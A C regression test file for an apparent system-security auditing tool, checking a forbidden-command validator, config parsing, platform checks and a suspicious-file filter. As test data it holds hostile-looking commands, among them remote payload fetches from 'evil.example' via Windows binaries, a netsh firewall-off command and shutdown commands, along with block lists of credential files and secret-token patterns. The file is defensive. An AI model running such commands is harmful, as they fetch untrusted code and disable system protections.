/* selftest_fix20261216az_a.c -- deep48 regression. */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"
static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static int g_cfgseq = 0;
int fix20261216az_a_selftest_failures(void) { return g_fail; }
int fix20261216az_a_selftest_skips(void) { return g_skip; }
#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)
static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}
static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "az: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644);
}
static void vwfile(const char *abs, const char *content)
{
    char *p = str_fmt("%s%s", g_vroot, abs);
    wfile(p, content);
    free(p);
}
static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "az cfg_load\n"); exit(1); }
    spath_release(p);
}
static void reset_env(void)
{
    rm_rf(g_vroot);
    mkdir_p(g_vroot, 0755);
    unsetenv("SUDO_USER");
    cfg_reset();
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:A:/home/alice:/bin/bash\n"
           "bob:x:1001:1001:B:/home/bob:/bin/bash\n");
    vwfile("/etc/group",
           "root:x:0:\nsudo:x:27:alice\nwheel:x:10:bob\n"
           "alice:x:1000:\nbob:x:1001:\n");
    vwfile("/etc/shadow",
           "root:!:19000:7:99999:7:::\n"
           "alice:$6$salt$hash:19000:7:99999:7:::\n"
           "bob:$6$salt$hash:19000:7:99999:7:::\n");
    vwfile("/etc/sudoers", "%sudo ALL=(ALL:ALL) ALL\n");
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_unix.so\n"
           "auth required pam_permit.so\n");
    vwfile("/etc/pam.d/common-account",
           "account required pam_unix.so\n"
           "account required pam_permit.so\n");
    vwfile("/etc/pam.d/common-session",
           "session required pam_permit.so\n");
    vwfile("/etc/pam.d/common-password",
           "password required pam_permit.so\n");
    vwfile("/etc/pam.d/login",
           "auth include common-auth\n"
           "account include common-account\n"
           "session include common-session\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/sudo",
           "auth include common-auth\n"
           "account include common-account\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/lightdm", "auth requisite pam_deny.so\n");
    {
        char *h = str_fmt("%s/home/alice", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/home/bob", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/root", g_vroot);
        mkdir_p(h, 0755); free(h);
    }
}
static char *read_all(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    char *big = NULL; size_t cap = 0, len = 0, n;
    char buf[8192];
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) {
        if (len + n + 1 > cap) { cap = (len + n + 1) * 2; big = realloc(big, cap); }
        memcpy(big + len, buf, n); len += n; big[len] = '\0';
    }
    fclose(f);
    if (!big) big = xstrdup("");
    return big;
}
static void lock_req(const char *file, const char *needle)
{
    char *big = read_all(file);
    if (big && strstr(big, needle)) {
        g_pass++; printf("PASS lock %s %s\n", file, needle);
    } else {
        g_fail++; printf("FAIL lock %s missing %s\n", file, needle);
    }
    free(big);
}
#define FORB(...) txn_step_forbidden((const char *const[]){__VA_ARGS__, NULL})
#define FORB_SH(s) FORB("bash", "-c", s)
#define FORB_PS(s) FORB("powershell", "-Command", s)


#include "../src/vendor/windows/checks.h"
extern int ccs_pack_entry_suspicious(const char *, int);
static void test_central48(void)
{
    reset_env();
    set_cfg("[core]\ndestructive = false\n[scenario]\n"
            "authorized_users = alice\nadmins = alice\n"
            "operator_user = alice\n");
    /* A-P1-1 carriers */
    char *regf = spath("evil.reg");
    wfile(regf, "Windows Registry Editor Version 5.00\n"
                "[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\"
                "Windows\\CurrentVersion\\Run]\n"
                "\"x\"=\"shutdown /s\"\n");
    CHECK(FORB("regedit","/s",regf)==1);
    CHECK(FORB("regedit","/s","/nonexistent/x.reg")==1);
    CHECK(FORB("regedit","/e","out.reg","HKLM\\SOFTWARE")==0);
    CHECK(FORB("regini","/nonexistent/x.ini")==1);
    CHECK(FORB("regini","-m","\\\\host","x.ini")==1);
    CHECK(FORB("gpupdate","/force")==0);
    CHECK(FORB("gpupdate","/boot")==1);
    CHECK(FORB("gpupdate","/logoff")==1);
    CHECK(FORB_PS("gpupdate /target:computer /boot")==1);
    CHECK(FORB("wsl","--list")==0);
    CHECK(FORB("wsl","--status")==0);
    CHECK(FORB("wsl","--shutdown")==1);
    CHECK(FORB("wsl","--terminate","Ubuntu")==1);
    CHECK(FORB("wsl","-e","reboot")==1);
    CHECK(FORB("wsl","-d","Ubuntu","shutdown","-h","now")==1);
    CHECK(FORB("wsl","-e","echo","hello")==0);
    CHECK(FORB("powercfg","/list")==0);
    CHECK(FORB("powercfg","/delete","scheme-guid")==1);
    CHECK(FORB("powercfg","/import","evil.pow")==1);
    CHECK(FORB("hh","https://evil.example/x.chm")==1);
    CHECK(FORB("hh")==0);
    CHECK(FORB("ieexec","https://evil.example/x")==1);
    CHECK(FORB("dfsvc","https://evil.example/x.application")==1);
    CHECK(FORB("presentationhost","evil.xaml")==1);
    CHECK(FORB("xwizard","RunWizard","{guid}")==1);
    CHECK(FORB("appinstaller","ms-appinstaller:?source=https://evil.example/x")==1);
    spath_release(regf);
    /* A-P1-2 netsh long prefix */
    CHECK(FORB("netsh","-r","host","-u","user","-p","pass",
               "-c","advfirewall","set","allprofiles",
               "state","off")==1);
    CHECK(FORB_PS("netsh -r host -u user -p pass -c advfirewall set allprofiles state off")==1);
    CHECK(FORB("netsh","advfirewall","show","allprofiles")==0);
    /* shutdown -a/-h */
    CHECK(FORB("shutdown","-a")==0);
    CHECK(FORB("shutdown","-h")==1);
    CHECK(FORB("shutdown","/a","/h")==1);
    CHECK(FORB_SH("shutdown -a")==0);
    CHECK(FORB_SH("shutdown /a /h")==1);
    reset_env();
}
static void test_config48(void)
{
    reset_env();
    /* A-P1-3 quoted comma name stays one item */
    set_cfg("[scenario]\n"
            "authorized_users = \"Smith, John\", alice\n"
            "admins = alice\noperator_user = alice\n");
    int n = 0;
    char **lst = cfg_get_list("scenario", "authorized_users", &n);
    CHECK(n == 2);
    CHECK(n >= 1 && strcmp(lst[0], "Smith, John") == 0);
    cfg_free_list(lst, n);
    /* A-P1-4 quoted # not a comment */
    set_cfg("[scenario]\n"
            "authorized_users = alice, \"Smith # Jr\" # note\n"
            "admins = alice\noperator_user = alice\n");
    lst = cfg_get_list("scenario", "authorized_users", &n);
    CHECK(n == 2);
    CHECK(n >= 2 && strcmp(lst[1], "Smith # Jr") == 0);
    cfg_free_list(lst, n);
    /* O'Brien apostrophe + real comment */
    set_cfg("[scenario]\n"
            "authorized_users = O'Brien, alice # comment\n"
            "admins = alice\noperator_user = alice\n");
    lst = cfg_get_list("scenario", "authorized_users", &n);
    CHECK(n == 2);
    CHECK(n >= 1 && strcmp(lst[0], "O'Brien") == 0);
    cfg_free_list(lst, n);
    /* operator root case-insensitive: ROOT declaration
     * must not protect/authorize as operator */
    set_cfg("[core]\ndestructive = false\n[scenario]\n"
            "authorized_users = alice\nadmins = alice\n"
            "operator_user = ROOT\n");
    CHECK(FORB("net","user","alice","/delete")==1);
    reset_env();
}
static void test_windows48(void)
{
    /* share ACL Allow/Deny + SID */
    CHECK(win_share_acl_broad("Everyone:Allow:Full:S-1-1-0")==1);
    CHECK(win_share_acl_broad("Everyone:Deny:Full:S-1-1-0")==0);
    CHECK(win_share_acl_broad("BUILTIN\\Users:Allow:Change:S-1-5-32-545")==1);
    CHECK(win_share_acl_broad("alice:Allow:Full:S-1-5-21-1")==0);
    CHECK(win_share_acl_broad("Everyone:Full")==1);
    CHECK(win_share_acl_broad("Everyone:Read")==0);
    CHECK(win_share_acl_broad("Konten:Allow:Full:S-1-5-32-545")==1);
    /* lockout verdict band */
    CHECK(win_lockout_threshold_verdict(5)==1);
    CHECK(win_lockout_threshold_verdict(10)==1);
    CHECK(win_lockout_threshold_verdict(999)!=1);
    /* source locks: Defender three classes, ForceAutoLogon,
     * hosts sysroot, env fixed vars */
    lock_req("src/vendor/windows/checks.c", "ExclusionIpAddress");
    lock_req("src/vendor/windows/checks.c", "AttackSurfaceReductionOnlyExclusions");
    lock_req("src/vendor/windows/checks.c", "ControlledFolderAccessAllowedApplications");
    lock_req("src/vendor/windows/checks.c", "ForceAutoLogon");
    lock_req("src/vendor/windows/checks.c", "hosts_path_alloc");
    lock_req("src/vendor/windows/checks.c", "hosts_nul_decode");
    lock_req("src/engine/windows.c", "CCS_USERPROFILE_DEGRADED");
    lock_req("src/engine/windows.c", "Windows_NT");
    lock_req("collector/vm-test-collect.ps1", "ExclusionIpAddress");
}
static void test_linux48(void)
{
    /* pam_time overnight real evaluation */
    CHECK(ccs_pam_time_window_hit(1,0,2200,600,2300)==1);
    CHECK(ccs_pam_time_window_hit(1,0,2200,600,300)==0);
    CHECK(ccs_pam_time_window_hit(0,1,2200,600,300)==1);
    CHECK(ccs_pam_time_window_hit(0,1,2200,600,1200)==0);
    CHECK(ccs_pam_time_window_hit(1,0,900,1700,1000)==1);
    CHECK(ccs_pam_time_window_hit(1,0,900,2400,2359)==1);
    CHECK(ccs_pam_time_window_hit(0,0,2200,600,2300)==0);
    /* sudoers quoted Defaults + scope continuation */
    CHECK(ccs_sudo_defaults_dangerous(
        "Defaults logfile=\"/var/log/a,exempt_group=x\"")==0);
    CHECK(ccs_sudo_defaults_dangerous(
        "Defaults:alice, bob exempt_group=wheel")==1);
    CHECK(ccs_sudo_defaults_dangerous(
        "Defaults exempt_group=wheel")==1);
    /* masked-runtime state */
    CHECK(eng_systemd_unitfile_state("masked-runtime")==4);
    CHECK(eng_systemd_unitfile_state("masked")==3);
    /* source locks */
    lock_req("src/vendor/linux/checks.c", "gdm_effective_conf()");
    lock_req("src/vendor/linux/checks.c", "sddm_conf_files");
    lock_req("src/vendor/linux/checks.c", "/usr/lib/sddm/sddm.conf.d");
    lock_req("src/engine/posix.c", "APT::Update::Error-Mode=any");
    lock_req("src/vendor/linux/checks_v1.c", "unmask");
    lock_req("src/core/txn.c", "verify_xattrs");
    lock_req("src/core/txn.c", "last_rollback_unreversed");
}
static void test_pack48(void)
{
    static const char *const bad[] = {
        "shadow", "x/passwd", "gshadow", "authorized_keys",
        "id_rsa", "id_rsa.pub", "credentials.json",
        ".netrc", ".envrc", "htpasswd", "token", "secret",
        "a.p12", "a.pfx", "a.kdbx", "a.log", "a.json",
        "a.txt", "a.md", "a.crt", "a.der", "a.db",
        "a.sqlite3", "a.gpg", "a.asc", "a.ppk", "a.keytab",
        "a.cer", "a.p7b", "a.dump", "a.scr", "a.vbs",
        "a.js", "a.wsf", "a.hta", "a.cpl", "a.ocx",
        "a.efi", "a.run",
        "a.appimage", "a.pkg", "a.dmg", "a.cab", "a.bz2", "a.xz", "a.zst",
        "a.properties", "a.reg", "a.pol", "scenario.txt",
        "manifest.json", "ccs-audit-out/x", NULL
    };
    for (int i = 0; bad[i]; i++)
        CHECK(ccs_pack_entry_suspicious(bad[i], 0)==1);
    CHECK(ccs_pack_entry_suspicious("profiles/debian12.conf",1)==0);
    CHECK(ccs_pack_entry_suspicious("ccs-audit.conf",1)==0);
    CHECK(ccs_pack_entry_suspicious("usr/share/zoneinfo/utc",0)==0);
    CHECK(ccs_pack_entry_suspicious(".cosmo",0)==0);
    /* parity locks across the four tables */
    lock_req("tools/cp-manifest-json.py", ".appimage");
    lock_req("tools/cp-manifest-json.py", "authorized_keys");
    lock_req(".gitignore", "**/authorized_keys");
    lock_req(".dockerignore", "**/authorized_keys");
    lock_req("collector/vm-test-collect.sh", "authorized_keys");
    lock_req("tools/build-input-hash.py", "KNOWN_TOP_DIRS");
    lock_req("tool/release.sh", "manifest 缺失");
}
static void test_collector48(void)
{
    lock_req("collector/vm-test-collect.ps1", "deep53-2026-12-22");
    lock_req("collector/vm-test-collect.sh", "deep53-2026-12-22");
    lock_req("collector/vm-test-collect.ps1", "whsec_");
    lock_req("collector/vm-test-collect.sh", "whsec_");
    lock_req("collector/vm-test-collect.ps1", "whsec_");
    lock_req("collector/vm-test-collect.sh", "dckr_pat_");
    lock_req("collector/vm-test-collect.ps1", "PRIVATE KEY(?: BLOCK)?");
    lock_req("collector/vm-test-collect.sh", "PuTTY-User-Key-File");
    lock_req("collector/vm-test-collect.ps1", "AQAAANCMnd8");
    lock_req("collector/vm-test-collect.sh", "AQAAANCMnd8");
    lock_req("collector/vm-test-collect.ps1", "StringComparer]::Ordinal");
    lock_req("collector/vm-test-collect.sh", "FIX_CHILD_PID");
    lock_req("collector/vm-test-collect.sh", "_kill_tree");
}
void run_fix20261216az_a_selftests(void)
{
    g_pass = g_fail = g_skip = 0;
    if (ccs_test_sandbox_mkdtemp(g_sandbox, sizeof(g_sandbox),
                                 "ccs-fix20261216az-a") != 0) {
        g_fail++;
        printf("FAIL fix20261216az_a mkdtemp\n");
        return;
    }
    chmod(g_sandbox, 0755);
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    reset_env();
    test_central48();
    test_config48();
    test_windows48();
    test_linux48();
    test_pack48();
    test_collector48();
    unsetenv("CCS_AUDIT_ROOT");
    unsetenv("SUDO_USER");
    cfg_reset();
    rm_rf(g_sandbox);
    printf("fix20261216az_a: %d pass, %d fail, %d skip\n",
           g_pass, g_fail, g_skip);
}
#else
void run_fix20261216az_a_selftests(void) {}
#endif
